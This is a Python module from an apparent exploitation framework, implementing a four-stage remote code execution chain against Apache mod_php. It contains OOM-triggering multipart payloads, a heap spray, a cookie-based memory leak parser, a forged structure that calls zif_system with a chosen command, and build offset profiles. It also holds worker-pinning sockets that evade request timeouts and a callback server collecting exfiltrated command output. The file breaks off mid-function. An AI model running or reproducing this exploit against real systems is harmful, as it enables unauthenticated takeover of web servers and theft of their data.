"""Real PHP2Shell RCE chain (`modphp-oom`) for Apache `mod_php` prefork.

Chain class: CVE-2026-109618 / CVE-2026-109619 cross-request OOM state corruption
(A1/B1/A2/B2 chain popularized by public research from 9bie). This is a clean-room
MIT implementation written from protocol/struct layout facts and verified live in
this repository's build environment. No unlicensed upstream source is vendored.

What makes this different from `session-lfi`:
  - session-lfi is classic PHP session poisoning + application LFI (needs an LFI
    sink and session.upload_progress.cleanup=Off; unrelated to the CVE patch floor).
  - modphp-oom exploits the actual PHP2Shell OOM / dangling session state bug in the
    PHP engine. It runs with stock PHP defaults (session.upload_progress.cleanup=On,
    display_errors=Off, memory_limit=128M on verified official build profile),
    needs NO application LFI, NO authentication, and NO session_start() on the page.

Four phases over pure HTTP (prefork worker pinned via partial-body holders when
workers > 1):
  A1: Nested multipart allocation pressure OOM during session cookie write/cleanup
      leaves PS(id) pointing into freed ZendMM chunk memory of a surviving worker.
  B1: Reclaim freed region with fake zend_string header; session ID handling reads
      out of bounds and returns adjacent heap bytes inside `Set-Cookie: PHPSESSID=...`.
      Decoding the cookie yields repeated zval_ptr_dtor pointers (-> libphp base)
      and a main-chunk bucket fingerprint (-> main ZendMM chunk base).
  A2: Cheap OOM from nested empty file fields leaves dangling PS(http_session_vars).
  B2: Spray fake zend_reference values + fake zend_array / execute_data / zend_string
      carrier so cleanup dereferences pDestructor = zif_system(command).

Honesty boundary:
  - Exploit profiles bind to specific PHP builds (libphp offsets + 128M heap layout).
    Default profile is official Docker `php:8.4.26-apache` (Debian trixie amd64).
    Custom calibrated builds can be supplied via `--profile-file`.
  - This chain is disruptive to individual PHP worker processes (OOM bailouts and
    possible worker segfaults after firing). Apache prefork parent respawns workers;
    never run against unpatched production systems without explicit authorization.
"""
from __future__ import annotations

import base64
import ipaddress
import json
import re
import socket
import statistics
import uuid
import ssl
import struct
import threading
import time
import urllib.parse
from collections import Counter
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path
from typing import Any
from urllib.parse import urljoin, urlsplit

from ..netpolicy import PolicyError, resolve_and_check
from .base import BaseChain, ChainBudgetExceeded, ChainContext, ChainResult

BOUNDARY = b"CCCCCCCCCC"
A1_PATH_QUERY = "?q0000000=v&q0000001=v&q0000002=v&q0000003=v&q0000004=v"

MODPHP_PROFILES: dict[str, dict[str, Any]] = {
    "official-8.4.26-apache-trixie-amd64": {
        "name": "official-8.4.26-apache-trixie-amd64",
        "php_version": "8.4.26",
        "sapi": "apache2handler",
        "arch": "x86_64",
        "libphp_sha256": "51663cf883b1223436d4c99f31dd0225735ea5573665e4242621eee7f4ee679c",
        "dtor_offset": 0x65EB60,
        "zif_offset": 0x465370,
        "ptr_max": 0x7FFFFFFFFFFF,
        "ptr_min": 0x7F0000000000,
        "delta_min": 0x1A00000,
        "delta_max": 0x1F00000,
        "s_off": 0xF8398,
        "main_bucket_count": 87,
        "leak_spec": ",".join(["G:511:0x137"] * 14 + ["G:400:0x137", "G:511:0x137", "X:900"]),
        "fake_len": 0xC8000,
        "expected_memory_limit": "128M",
        "notes": (
            "Exact official php:8.4.26-apache build (libphp.so sha256 51663cf8...), "
            "stock php.ini-production (memory_limit=128M, display_errors=Off, "
            "session.upload_progress.cleanup=On). Verified live on both single-worker "
            "and stock MaxRequestWorkers=150 prefork configs."
        ),
    },
}

_SAFE_OUTDIR = re.compile(r"^/[A-Za-z0-9_./-]+$")


def _nest_key(i: int, depth: int, pad: int) -> bytes:
    base = f"files[R{i:05d}{'K' * pad}]".encode()
    return base + b"[a]" * (depth - 2)


def _part(buf: bytearray, name: bytes, value: bytes = b"",
          filename: bytes | None = None, ctype: bytes | None = None) -> None:
    buf.extend(b"--" + BOUNDARY + b'\r\nContent-Disposition: form-data; name="' + name + b'"')
    if filename is not None:
        buf.extend(b'; filename="' + filename + b'"')
    buf.extend(b"\r\n")
    if ctype is not None:
        buf.extend(b"Content-Type: " + ctype + b"\r\n")
    buf.extend(b"\r\n" + value + b"\r\n")


def build_a1_body() -> bytes:
    """A1 multipart body that OOMs at the END-cleanup session cookie stage."""
    buf = bytearray()
    _part(buf, b"PHPSESSID", bytes.fromhex("00"))
    for i in range(860):
        ctype = b"C" * 103 if i == 0 else (b"C" * 231 if i == 1 else b"application/octet-stream")
        fn = b"A" if i in (0, 1) else b""
        buf.extend(b"--" + BOUNDARY + b'\r\nContent-Disposition: form-data; name="' + _nest_key(i, 64, 90) + b'"')
        buf.extend(b'; filename="' + fn + b'"')
        buf.extend(b"\r\nContent-Type: " + ctype + b"\r\n\r\n")
    for i in range(14):
        _part(buf, f"f{i:04d}".encode().ljust(103, b"x")[:103], b"v" * 8)
    for i in range(78):
        _part(buf, f"b{i:04d}".encode(), b"B" * 8000)
    for i in range(20):
        _part(buf, f"u{i:02d}".encode(), b"U" * 4000)
    _part(buf, b"PHP_SESSION_UPLOAD_PROGRESS", b"k" * 4000)
    buf.extend(b"--" + BOUNDARY + b"--\r\n")
    return bytes(buf)


def _b1_tag(idx: int, tagged: bool) -> bytes:
    return (b"/" + f"{idx % 100:02d}".encode() + b"BBBBB") if tagged else b"BBBB/BBB"


def _b1_fill_value(pages: int, page: int, fake_len: int, idx: int, tagged: bool) -> bytes:
    length = pages * 4096 - 25
    v = bytearray(b"A" * length)
    hdr = page * 0x1000 - 0x1018
    if 0 <= hdr and hdr + 32 <= length:
        struct.pack_into("<I", v, hdr, 0)
        struct.pack_into("<I", v, hdr + 4, 0x16)
        struct.pack_into("<Q", v, hdr + 8, 0)
        struct.pack_into("<Q", v, hdr + 0x10, fake_len)
        tag = _b1_tag(idx, tagged)
        v[hdr + 0x18:hdr + 0x18 + len(tag)] = tag
    return bytes(v)


def build_b1_leak_body(spec: str, fake_len: int = 0xC8000, name_len: int = 120) -> bytes:
    """B1 multi-stage reclaim + OOB session-id leak body (sent chunked)."""
    buf = bytearray()
    _part(buf, b"PHPSESSID", b"a")
    tokens = [t for t in spec.replace(",", " ").split() if t]
    has_progress = any(t.partition(":")[0] == "P" for t in tokens)
    if not has_progress:
        _part(buf, b"PHP_SESSION_UPLOAD_PROGRESS", b"k0")
    idx = 0
    for tok in tokens:
        kind, _, arg = tok.partition(":")
        if kind in ("F", "S"):
            pages = int(arg, 0)
            length = pages * 4096 - 25
            _part(buf, (b"f%04d" % idx).ljust(name_len, b"f")[:name_len], (b"A" if kind == "F" else b"S") * length)
            idx += 1
        elif kind == "A":
            page = int(arg, 0)
            length = 4096 * 8 - 25
            v = bytearray(b"A" * length)
            hdr = page * 0x1000 - 0x1018
            if 0 <= hdr and hdr + 32 <= length:
                struct.pack_into("<I", v, hdr, 0)
                struct.pack_into("<I", v, hdr + 4, 0x16)
                struct.pack_into("<Q", v, hdr + 8, 0)
                struct.pack_into("<Q", v, hdr + 0x10, fake_len)
                tag = _b1_tag(idx, True)
                v[hdr + 0x18:hdr + 0x20] = tag
            _part(buf, (b"f%04d" % idx).ljust(name_len, b"f")[:name_len], bytes(v))
            idx += 1
        elif kind == "G":
            p_s, _, pg_s = arg.partition(":")
            v = _b1_fill_value(int(p_s, 0), int(pg_s, 0), fake_len, idx, True)
            _part(buf, (b"f%04d" % idx).ljust(name_len, b"f")[:name_len], v)
            idx += 1
        elif kind == "X":
            for _ in range(int(arg, 0)):
                _part(buf, (b"x%05d" % idx) + b"[a]" * 12, b"v")
                idx += 1
        else:
            raise ValueError(f"Unsupported leak spec item {tok!r}")
    buf.extend(b"--" + BOUNDARY + b"--\r\n")
    return bytes(buf)


def build_a2_body() -> bytes:
    """A2 cheap-OOM body (880 nested empty file fields, 115 bin-32 fillers)."""
    buf = bytearray()
    _part(buf, b"PHPSESSID", b"a" * 32)
    _part(buf, b"PHP_SESSION_UPLOAD_PROGRESS", b"k0")
    for i in range(115):
        _part(buf, f"{i:03d}".encode(), b"x")
    for i in range(880):
        buf.extend(b"--" + BOUNDARY + b'\r\nContent-Disposition: form-data; name="' + _nest_key(i, 64, 0) + b'"')
        buf.extend(b'; filename=""\r\nContent-Type: application/octet-stream\r\n\r\n')
    buf.extend(b"--" + BOUNDARY + b"--\r\n")
    return bytes(buf)


def build_fake_ht(htdata: int, zif_addr: int, cmd: bytes) -> bytes:
    """384-byte fake zend_array + execute_data + zend_string carrier for zif_system."""
    if len(cmd) > 200:
        raise ValueError(f"Command carrier exceeds 200 bytes (got {len(cmd)}). Shorten command or use staging.")
    ht = bytearray(384)
    struct.pack_into("<II", ht, 0x00, 1, 7)              # gc refcount=1, type IS_ARRAY(7)
    struct.pack_into("<II", ht, 0x08, 0x10, 0xFFFFFFF8)  # flags, nTableMask
    struct.pack_into("<Q", ht, 0x10, htdata + 0x20)      # arData
    struct.pack_into("<II", ht, 0x18, 1, 1)              # nNumUsed / nNumOfElements
    struct.pack_into("<II", ht, 0x20, 8, 0)              # nTableSize
    struct.pack_into("<Q", ht, 0x28, 0)
    struct.pack_into("<Q", ht, 0x30, zif_addr)           # pDestructor -> zif_system
    e = 0x20
    for off, val in ((0x00, 0), (0x08, 0), (0x10, zif_addr), (0x18, 0), (0x20, 0),
                     (0x30, 0), (0x38, 0)):
        struct.pack_into("<Q", ht, e + off, val)
    struct.pack_into("<I", ht, e + 0x28, 0)
    struct.pack_into("<I", ht, e + 0x2C, 1)              # num_args = 1
    struct.pack_into("<I", ht, e + 0x40, 0)
    struct.pack_into("<Q", ht, e + 0x50, htdata + 0x80)  # arg1 zend_string*
    struct.pack_into("<I", ht, e + 0x58, 6)              # arg1 type IS_STRING(6)
    struct.pack_into("<II", ht, 0x80, 1, 0x106)          # zend_string gc: rc=1, IS_STRING flags
    struct.pack_into("<Q", ht, 0x88, 0)
    struct.pack_into("<Q", ht, 0x90, len(cmd))
    ht[0x98:0x98 + len(cmd)] = cmd
    ht[0x98 + len(cmd)] = 0
    return bytes(ht)


def build_b2_body(ht_bytes: bytes, s_addr: int, vl: int = 384,
                  n1: int = 500, n2: int = 495) -> bytes:
    """B2 fake-reference spray body carrying the fake HashTable field."""
    slot = bytearray(32)
    struct.pack_into("<I", slot, 0, 1)       # refcount = 1 (destruct when released)
    slot[4] = 0x0A                          # IS_REFERENCE
    struct.pack_into("<Q", slot, 8, s_addr)  # ref_ptr -> fake HashTable S
    struct.pack_into("<I", slot, 16, 0x0107)
    spray = bytearray(b"S" * vl)
    for off in range(8, vl - 32 + 1, 32):
        spray[off:off + 32] = slot

    def named_field(prefix: bytes, i: int) -> bytes:
        return (prefix + f"{i:09d}".encode())[:10]

    buf = bytearray()
    for i in range(n1):
        _part(buf, named_field(b"s", i), bytes(spray))
    _part(buf, b"ht", ht_bytes)
    _part(buf, b"PHPSESSID", b"a" * 32)
    _part(buf, b"PHP_SESSION_UPLOAD_PROGRESS", b"k0")
    for i in range(n2):
        _part(buf, named_field(b"t", i), bytes(spray))
    buf.extend(b"--" + BOUNDARY + b"--\r\n")
    return bytes(buf)


def parse_cookie_leak(raw_resp: bytes, profile: dict[str, Any]) -> dict[str, Any]:
    """Extract libphp base and candidate main chunk bases from B1 Set-Cookie leak."""
    m = re.search(rb"Set-Cookie:\s*PHPSESSID=([^;\r\n]*)", raw_resp, flags=re.I)
    if not m:
        raise ValueError(f"B1 response has no PHPSESSID Set-Cookie (len={len(raw_resp)})")
    dec = urllib.parse.unquote_to_bytes(m.group(1).decode("latin1"))
    pmin = int(profile.get("ptr_min", 0x7F0000000000))
    pmax = int(profile["ptr_max"])
    counts: Counter[int] = Counter()
    for off in range(0, max(0, len(dec) - 8), 8):
        q = struct.unpack_from("<Q", dec, off)[0]
        if pmin <= q <= pmax:
            counts[q] += 1
    if not counts:
        raise ValueError(f"No heap pointers in decoded cookie leak ({len(dec)} bytes)")
    zdtor, _ = counts.most_common(1)[0]
    lib_base = zdtor - int(profile["dtor_offset"])
    buckets: Counter[int] = Counter()
    for q, c in counts.items():
        buckets[q & ~0x1FFFFF] += c
    if not buckets:
        raise ValueError("No pointer buckets in leak")
    lib_bucket = zdtor & ~0x1FFFFF
    id_bucket = buckets.most_common(1)[0][0]
    cands = [(b, c) for b, c in buckets.most_common() if b not in (lib_bucket, id_bucket)]
    target_cnt = int(profile.get("main_bucket_count", 87))
    cands.sort(key=lambda item: (abs(item[1] - target_cnt), item[1]))
    return {
        "leak_decoded_bytes": len(dec),
        "zdtor_addr": zdtor,
        "libphp_base": lib_base,
        "buckets": buckets.most_common(8),
        "main_candidates": [b for b, _ in cands[:3]],
        "candidate_counts": {hex(b): c for b, c in cands[:3]},
    }


def _int_field(val: Any) -> int:
    if isinstance(val, str):
        return int(val, 0)
    return int(val)


def load_profile(name: str, profile_file: str | None = None) -> dict[str, Any]:
    if profile_file:
        data = json.loads(Path(profile_file).read_text(encoding="utf-8"))
        if isinstance(data, dict) and "profiles" in data and isinstance(data["profiles"], dict):
            if name not in data["profiles"]:
                raise ValueError(f"Profile {name!r} not found in {profile_file}")
            data = data["profiles"][name]
        prof = dict(data)
    else:
        if name not in MODPHP_PROFILES:
            raise ValueError(f"Unknown modphp-oom profile {name!r}; built-in: {', '.join(MODPHP_PROFILES)} "
                             "(or supply --profile-file for custom calibrated builds)")
        prof = dict(MODPHP_PROFILES[name])
    for k in ("dtor_offset", "zif_offset", "ptr_max", "ptr_min", "delta_min", "delta_max", "s_off", "fake_len"):
        if k in prof:
            prof[k] = _int_field(prof[k])
    prof.setdefault("ptr_min", 0x7F0000000000)
    prof.setdefault("main_bucket_count", 87)
    for req in ("dtor_offset", "zif_offset", "ptr_max", "delta_min", "delta_max", "s_off", "leak_spec"):
        if req not in prof:
            raise ValueError(f"Profile missing required field {req!r}")
    prof.setdefault("fake_len", 0xC8000)
    return prof


class _OomHttpTransport:
    """Raw-socket HTTP transport for pre-RINIT OOM requests (tolerates early close)."""

    def __init__(self, client: Any, context: ChainContext, url: str) -> None:
        self.url = url
        self.client = client
        self.context = context
        rt = resolve_and_check(url, scope=client.scope, allow_private=client.allow_private)
        self.scheme = rt.scheme
        self.host = rt.host
        self.port = rt.port
        self.connect_ip = rt.connect_ip
        self.path = rt.path or "/"
        self.query = rt.query or ""
        self.https = (rt.scheme == "https")
        self.host_hdr = f"{rt.host}:{rt.port}" if rt.port not in (80, 443) else rt.host
        self.timeout = float(client.timeout or 30.0)
        self.insecure = bool(client.insecure)
        self.origin = f"{rt.scheme}://{self.host_hdr}"

    def chain_path(self, extra_query: str = "") -> str:
        """Build request path preserving original URL query, merged with extra params via '&'."""
        parts = []
        if self.query:
            parts.append(self.query)
        if extra_query:
            parts.append(extra_query.lstrip("?"))
        return self.path + ("?" + "&".join(parts) if parts else "")

    def _tick(self, n: int = 1) -> None:
        b = getattr(self.client, "budget", None)
        mx = getattr(self.client, "max_requests", None)
        if b is not None and mx is not None and b["count"] + n > mx:
            raise ChainBudgetExceeded(f"request budget would exceed {mx} (used {b['count']})")
        if b is not None:
            b["count"] += n
        self.client.requests_sent += n
        # Respect deadline.
        self.context.op_timeout()

    def _open(self, timeout_s: float) -> socket.socket:
        s = socket.create_connection((self.connect_ip, self.port), timeout=min(timeout_s, 30.0))
        if self.https:
            ctx = (ssl._create_unverified_context() if self.insecure
                   else ssl.create_default_context())
            s = ctx.wrap_socket(s, server_hostname=self.host)
        s.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
        s.settimeout(timeout_s)
        return s

    def _recv_all(self, s: socket.socket, read_cap: int) -> bytes:
        out = bytearray()
        try:
            while len(out) < read_cap:
                piece = s.recv(65536)
                if not piece:
                    break
                out.extend(piece)
        except OSError:
            pass
        return bytes(out)

    def post_chunked(self, path_q: str, body: bytes, timeout_s: float = 180.0) -> bytes:
        self._tick(1)
        hdr = (f"POST {path_q} HTTP/1.1\r\nHost: {self.host_hdr}\r\n"
               f"Content-Type: multipart/form-data; boundary={BOUNDARY.decode()}\r\n"
               "Transfer-Encoding: chunked\r\nConnection: close\r\n\r\n").encode("latin1")
        s = self._open(min(timeout_s, max(5.0, self.context.remaining())))
        s.settimeout(min(timeout_s, max(5.0, self.context.remaining())))
        try:
            try:
                s.sendall(hdr)
                view = memoryview(body)
                step = 65536
                for off in range(0, len(body), step):
                    piece = view[off:off + step]
                    s.sendall(f"{len(piece):x}\r\n".encode("ascii") + bytes(piece) + b"\r\n")
                s.sendall(b"0\r\n\r\n")
            except OSError:
                pass
            return self._recv_all(s, 16 << 20)
        finally:
            try:
                s.close()
            except OSError:
                pass

    def post_plain(self, path: str, body: bytes, timeout_s: float = 120.0) -> tuple[bytes, float]:
        self._tick(1)
        hdr = (f"POST {path} HTTP/1.1\r\nHost: {self.host_hdr}\r\n"
               f"Content-Type: multipart/form-data; boundary={BOUNDARY.decode()}\r\n"
               f"Content-Length: {len(body)}\r\nConnection: close\r\n\r\n").encode("latin1")
        t0 = time.monotonic()
        s = self._open(min(timeout_s, max(5.0, self.context.remaining())))
        s.settimeout(min(timeout_s, max(5.0, self.context.remaining())))
        try:
            try:
                s.sendall(hdr)
                view = memoryview(body)
                for off in range(0, len(body), 262144):
                    s.sendall(view[off:off + 262144])
            except OSError:
                pass
            resp = self._recv_all(s, 4 << 20)
            return resp, time.monotonic() - t0
        finally:
            try:
                s.close()
            except OSError:
                pass

    def get(self, path_q: str, timeout_s: float = 15.0) -> tuple[int, bytes]:
        self._tick(1)
        hdr = (f"GET {path_q} HTTP/1.1\r\nHost: {self.host_hdr}\r\n"
               "Connection: close\r\n\r\n").encode("latin1")
        s = self._open(min(timeout_s, max(5.0, self.context.remaining())))
        s.settimeout(min(timeout_s, max(5.0, self.context.remaining())))
        try:
            try:
                s.sendall(hdr)
            except OSError:
                pass
            raw = self._recv_all(s, 16 << 20)
        finally:
            try:
                s.close()
            except OSError:
                pass
        head, sep, body = raw.partition(b"\r\n\r\n")
        m = re.match(rb"HTTP/1\.[01]\s+(\d{3})", head)
        status = int(m.group(1)) if m else 0
        if not sep:
            return status, b""
        if b"transfer-encoding:" in head.lower() and b"chunked" in head.lower():
            body = self._dechunk(body)
        else:
            cm = re.search(rb"content-length:\s*(\d+)", head, flags=re.I)
            if cm:
                body = body[:int(cm.group(1))]
        return status, body

    @staticmethod
    def _dechunk(raw: bytes) -> bytes:
        out = bytearray()
        pos = 0
        while pos < len(raw):
            nl = raw.find(b"\r\n", pos)
            if nl < 0:
                break
            line = raw[pos:nl].split(b";", 1)[0].strip()
            try:
                size = int(line, 16)
            except ValueError:
                break
            if size == 0:
                break
            pos = nl + 2
            out.extend(raw[pos:pos + size])
            pos += size + 2
        return bytes(out)

    def open_holder(self, count: int, settle_s: float = 0.0) -> list[socket.socket]:
        socks: list[socket.socket] = []
        for i in range(count):
            try:
                s = self._open(5.0)
                req = (f"POST {self.chain_path()} HTTP/1.1\r\nHost: {self.host_hdr}\r\n"
                       "Content-Type: application/x-www-form-urlencoded\r\n"
                       "Content-Length: 10485760\r\nConnection: keep-alive\r\n\r\nx").encode("latin1")
                s.sendall(req)
                socks.append(s)
            except OSError:
                break
            time.sleep(0.01)
        if settle_s > 0:
            time.sleep(settle_s)
        return socks

    @staticmethod
    def close_sockets(socks: list[socket.socket]) -> None:
        for s in socks:
            try:
                s.close()
            except OSError:
                pass


class _OobCollector:
    """Tiny local HTTP server collecting POSTed command output by random token path."""

    def __init__(self, bind_ip: str = "127.0.0.1", port: int = 0) -> None:
        self.received: dict[str, list[bytes]] = {}
        self._cv = threading.Condition()
        outer = self

        class H(BaseHTTPRequestHandler):
            def do_POST(self) -> None:  # noqa: N802
                tok = urllib.parse.urlsplit(self.path).path.strip("/").split("/")[-1]
                try:
                    n = int(self.headers.get("Content-Length") or "0")
                except ValueError:
                    n = 0
                data = self.rfile.read(min(max(n, 0), 4 << 20)) if n > 0 else b""
                with outer._cv:
                    outer.received.setdefault(tok, []).append(data)
                    outer._cv.notify_all()
                body = b"ok"
                self.send_response(200)
                self.send_header("Content-Length", str(len(body)))
                self.end_headers()
                self.wfile.write(body)

            def log_message(self, *args: Any) -> None:
                pass

        self.httpd = ThreadingHTTPServer((bind_ip, port), H)
        self.httpd.daemon_threads = True
        self.port = int(self.httpd.server_address[1])
        self.thread = threading.Thread(target=self.httpd.serve_forever, kwargs={"poll_interval": 0.2}, daemon=True)
        self.thread.start()

    def wait_for(self, token: str, timeout_s: float = 8.0) -> bytes | None:
        deadline = time.monotonic() + timeout_s
        with self._cv:
            while token not in self.received and time.monotonic() < deadline:
                self._cv.wait(timeout=min(0.5, max(0.05, deadline - time.monotonic())))
            if token in self.received and self.received[token]:
                return b"\n".join(self.received[token])
        return None

    def close(self) -> None:
        try:
            self.httpd.shutdown()
            self.httpd.server_close()
        except Exception:
            pass


class ModPhpOomShell:
    """Reusable session handle over a leaked worker for one or many RCE commands."""

    def __init__(self, url: str, *, context: ChainContext,
                 profile: str = "official-8.4.26-apache-trixie-amd64",
                 profile_file: str | None = None,
                 workers: int = 150, proof_mode: str = "auto",
                 write_dir: str | None = None, fetch_base: str | None = None,
                 fetch_url: str | None = None, callback_url: str | None = None,
                 oob_bind: str | None = None, oob_port: int = 0,
                 sleep_s: float = 4.0, retries: int = 4, hold_settle_s: float = 0.0) -> None:
        self.context = context
        self.tr = _OomHttpTransport(context.client, context, url)
        self.prof = load_profile(profile, profile_file)
        self.profile_name = profile_file or profile
        self.workers = max(1, int(workers))
        if write_dir and not _SAFE_OUTDIR.match(write_dir):
            raise ValueError(f"write_dir must be an absolute path without spaces/metachars: {write_dir!r}")
        if write_dir and ".." in write_dir.split("/"):
            raise ValueError("write_dir must not contain '..'")
        self.write_dir = write_dir
        self.fetch_base = fetch_base
        self.fetch_url = fetch_url
        self.callback_url = callback_url
        self.oob_bind = oob_bind
        self.oob_port = int(oob_port or 0)
        self.hold_settle_s = float(hold_settle_s or 0.0)
        if not (0 <= self.oob_port <= 65535):
            raise ValueError(f"Invalid --oob-port {self.oob_port}; choose 0 (random) or 1-65535.")
        self.sleep_s = max(1.0, min(15.0, float(sleep_s)))
        is_loop = ipaddress.ip_address(self.tr.connect_ip).is_loopback
        if proof_mode == "auto":
            if write_dir or fetch_url:
                self.proof_mode = "web"
            elif is_loop:
                self.proof_mode = "oob"
            else:
                self.proof_mode = "blind"
        else:
            self.proof_mode = proof_mode
        if self.proof_mode not in ("web", "oob", "blind"):
            raise ValueError(f"Invalid proof_mode {proof_mode!r}; choose auto/web/oob/blind")

        self.oob_server: _OobCollector | None = None
        self.oob_url_base = ""
        self.holders: list[socket.socket] = []
        self._holder_stop = threading.Event()
        self._holder_thread: threading.Thread | None = None
        self.lib: int = 0
        self.zif: int = 0
        self.cands: list[int] = []
        self.leak_info: dict[str, Any] = {}
        self.opened = False
        self.retries = max(1, min(10, int(retries)))
        self._blind_controls: list[float] | None = None
        self.preflight_error: str | None = None
        self.preflight_status: int | None = None
        self._preflight_aborted = False

        if self.proof_mode == "web" and not (write_dir or fetch_url):
            raise ValueError("proof_mode='web' requires write_dir (target writable web directory) or fetch_url.")
        if self.proof_mode == "oob":
            bind_ip = self.oob_bind or ("127.0.0.1" if is_loop else "0.0.0.0")
            try:
                self.oob_server = _OobCollector(bind_ip=bind_ip, port=self.oob_port)
            except OSError as exc:
                raise ValueError(
                    f"OOB collector could not bind {bind_ip}:{self.oob_port} ({exc}). "
                    "If --oob-port is fixed, use a free port (parallel batch targets cannot share one fixed port)."
                ) from exc
            if callback_url:
                base = callback_url.rstrip("/")
                sp = urlsplit(base)
                # If callback_url omits an explicit port, append our collector's actual bound port.
                if sp.scheme and sp.netloc and "@" not in sp.netloc and ":" not in sp.netloc:
                    base = f"{sp.scheme}://{sp.netloc}:{self.oob_server.port}{sp.path}"
                self.oob_url_base = base
            else:
                url_host = "127.0.0.1" if is_loop else self._guess_local_ip_for_target()
                self.oob_url_base = f"http://{url_host}:{self.oob_server.port}/cb"

    def _guess_local_ip_for_target(self) -> str:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            s.connect((self.tr.connect_ip, self.tr.port))
            ip = s.getsockname()[0]
            s.close()
            return ip
        except OSError:
            return "127.0.0.1"

    def _holder_trickle(self) -> None:
        """Keep partial-body holders active above Apache mod_reqtimeout minrate=500 B/s.

        Official Apache loads mod_reqtimeout with body=10,minrate=500: idle holders are killed
        after ~10s. Streaming 2048 bytes per second per holder keeps rate well above minrate
        while 10MB Content-Length never completes within session lifetime.
        """
        socks = list(self.holders)
        for s in socks:
            try:
                s.setblocking(False)
            except OSError:
                pass
        chunk = b"A" * 2048
        while not self._holder_stop.is_set():
            for s in socks:
                try:
                    s.send(chunk)
                except (BlockingIOError, InterruptedError):
                    pass
                except OSError:
                    pass
            self._holder_stop.wait(1.0)

    def _preflight(self) -> bool:
        """Run normal GET on target path+query before opening any holder sockets. False on hard 404/410."""
        st, _wb = self.tr.get(self.tr.chain_path(), timeout_s=15.0)
        if st in (404, 410):
            self.preflight_status = st
            self._preflight_aborted = True
            self.preflight_error = (
                f"Preflight HTTP {st}: target path '{self.tr.chain_path()}' was NOT found on target; NO PHP script ran and zero OOM payloads were sent. "
                "Fix: create/mount a real index.php in target docroot (official php:*-apache images ship an EMPTY /var/www/html!) "
                "or pass -u an existing PHP-handled URL on the target."
            )
            return False
        return True

    def open(self) -> dict[str, Any]:
        try:
            if not self._preflight():
                self.close()
                return {
                    "opened": False,
                    "status": "PREREQ_NOT_MET",
                    "rce_confirmed": False,
                    "details": self.preflight_error,
                    "proof_mode": self.proof_mode,
                    "diagnostics": {
                        "preflight_http_status": self.preflight_status,
                        "preflight_aborted": True,
                        "oom_sent": False,
                    },
                }
            hcount = self.workers - 1 if self.workers > 1 else 0
            if hcount > 0:
                self.holders = self.tr.open_holder(hcount, settle_s=0.0)
                self._holder_stop.clear()
                self._holder_thread = threading.Thread(target=self._holder_trickle, daemon=True, name="jlf-holder-keepalive")
                self._holder_thread.start()
                # Official Apache prefork defaults StartServers=5 and spawns workers gradually (~10-12s
                # to fill 150 slots). Holders must all be accepted into busy workers before phase A1 runs.
                default_settle = 12.0 if hcount >= 50 else max(1.5, 0.08 * hcount)
                settle = self.hold_settle_s if self.hold_settle_s > 0 else default_settle
                self._holder_stop.wait(settle)
            ok = self._leak_loop(max_tries=self.retries)
            if not ok:
                preflight = self._preflight_aborted
                self.close()
                details = self.preflight_error if preflight and self.preflight_error else (
                    f"Stage 1/2 A1/B1 OOM cookie leak did not reproduce after {self.retries} attempts on {self.tr.url} "
                    f"(host={self.tr.host}:{self.tr.port}). Causes: target not Apache mod_php prefork, "
                    f"patched PHP, upload_progress disabled, build/heap layout mismatch with profile "
                    f"{self.profile_name!r}, or worker pinning mismatch (try --workers 1 or 150)."
                )
                return {
                    "opened": False,
                    "status": "PREREQ_NOT_MET",
                    "rce_confirmed": False,
                    "details": details,
                    "proof_mode": self.proof_mode,
                    "diagnostics": {
                        "preflight_http_status": self.preflight_status,
                        "preflight_aborted": preflight,
                        "oom_sent": not preflight,
                    },
                }
            self.opened = True
            return {
                "opened": True,
                "libphp_base": hex(self.lib),
                "zif_system": hex(self.zif),
                "main_candidates": [hex(c) for c in self.cands],
                "leak_decoded_bytes": self.leak_info.get("leak_decoded_bytes"),
                "proof_mode": self.proof_mode,
            }
        except Exception:
            self.close()
            raise

    def _leak_once(self) -> bool:
        warm_path = self.tr.chain_path()
        st, _wb = self.tr.get(warm_path, timeout_s=15.0)
        if st in (404, 410):
            self.preflight_status = st
            self._preflight_aborted = True
            self.preflight_error = (
                f"Preflight HTTP {st}: target path '{warm_path}' was NOT found on target; NO PHP script ran and zero OOM payloads were sent. "
                "Fix: create/mount a real index.php in target docroot (official php:*-apache images ship an EMPTY /var/www/html!) "
                "or pass -u an existing PHP-handled URL on the target."
            )
            return False
        a1 = build_a1_body()
        self.tr.post_chunked(self.tr.chain_path(A1_PATH_QUERY.lstrip("?")), a1, timeout_s=min(180.0, max(10.0, self.context.remaining())))
        time.sleep(0.2)
        b1 = build_b1_leak_body(self.prof["leak_spec"], self.prof["fake_len"])
        resp = self.tr.post_chunked(self.tr.chain_path(), b1, timeout_s=min(180.0, max(10.0, self.context.remaining())))
        try:
            info = parse_cookie_leak(resp, self.prof)
        except ValueError:
            return False
        raw_cands = info["main_candidates"]
        if not raw_cands:
            return False
        delta = info["libphp_base"] - raw_cands[0]
        if not (self.prof["delta_min"] <= delta <= self.prof["delta_max"]):
            return False
        cands = list(raw_cands)
        self.lib = info["libphp_base"]
        self.zif = self.lib + self.prof["zif_offset"]
        self.cands = cands
        self.leak_info = info
        return True

    def _leak_loop(self, max_tries: int = 3) -> bool:
        for _ in range(max_tries):
            try:
                if self._leak_once():
                    return True
            except ChainBudgetExceeded:
                raise
            except Exception:
                if self._preflight_aborted:
                    return False
            if self._preflight_aborted:
                return False
            time.sleep(0.2)
        return False

    def _fire(self, s_addr: int, cmd_bytes: bytes) -> float:
        a2 = build_a2_body()
        self.tr.post_plain(self.tr.chain_path(), a2, timeout_s=120.0)
        time.sleep(0.2)
        ht = build_fake_ht(s_addr, self.zif, cmd_bytes)
        b2 = build_b2_body(ht, s_addr)
        _resp, dur = self.tr.post_plain(self.tr.chain_path(), b2, timeout_s=60.0)
        return dur

    def _fetch_candidates(self, fname: str) -> list[str]:
        origin = self.tr.origin
        if self.fetch_url:
            sp = urlsplit(self.fetch_url)
            return [sp.path or "/"]
        out: list[str] = []
        if self.fetch_base:
            base = self.fetch_base.rstrip("/")
            sp = urlsplit(base + "/" + fname)
            out.append(sp.path or "/")
        sp_t = urlsplit(self.tr.path)
        sdir = (sp_t.path or "/index.php").rsplit("/", 1)[0] or ""
        for p in (f"{sdir}/{fname}", f"/{fname}", f"/out/{fname}", f"/uploads/{fname}"):
            if p not in out:
                out.append(p)
        _ = origin
        return out

    def _try_run_on_candidates(self, command: str, *, collect: bool) -> tuple[bool, str, dict[str, Any], str]:
